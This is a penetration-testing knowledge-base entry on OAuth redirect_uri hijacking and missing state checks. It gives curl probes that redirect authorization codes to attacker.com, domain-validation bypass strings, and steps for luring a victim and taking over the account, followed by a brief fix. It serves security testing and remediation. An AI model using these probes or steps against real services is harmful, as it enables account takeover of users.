---
title: OAuth redirect_uri hijacking / missing state (account takeover)
cve: none (implementation flaw)
severity: high
cvss: 8.6
product: In-house third-party login (Google/WeChat/Telegram)
versions: any
ports: 80, 443
keywords: oauth, redirect_uri, state, login, takeover, sso
entry: /oauth/authorize?redirect_uri= can be tampered with
verified: false
sources: compiled from public material (implementation flaw class)
---

## Fingerprint

```
GET /oauth/authorize?client_id=..&redirect_uri=..&response_type=code
callback page /oauth/callback?code=
```

## Preconditions

- Loose callback domain validation (prefix/suffix/subdomain/open redirect).

## PoC

```bash
# 1) Change the callback to an attacker domain
curl -s -D- -o /dev/null 'https://target/oauth/authorize?client_id=web&redirect_uri=https://attacker.com/cb&response_type=code&state=x' \
  | grep -i location
# Location contains attacker.com and code= = hit

# 2) Subdomain/suffix bypass
#   https://target.com.attacker.com
#   https://attacker.com/target.com
#   https://target.com@attacker.com
# 3) Use an in-site open redirect as a hop (/jump?url=)
curl -s -D- -o /dev/null 'https://target/oauth/authorize?client_id=web&redirect_uri=https://target/jump?url=https://attacker.com&response_type=code'
```

```bash
# 4) Also test for missing state: remove state and see whether it is still accepted (allows CSRF binding of an attacker account)
```

## Exploitation steps

1. First test whether strict matching can be bypassed (read-only, inspect Location);
2. On a hit, lure the victim into clicking the link so the code lands on the attacker;
3. Exchange the code for a token -> takeover;
4. Evidence: Location header + record of the code landing.

## Fix and mitigation

- Exact-match redirect_uri allowlist; enforce state with one-time validation; bind code to PKCE.

## References

- OAuth 2.0 security best practices; CWE-601.
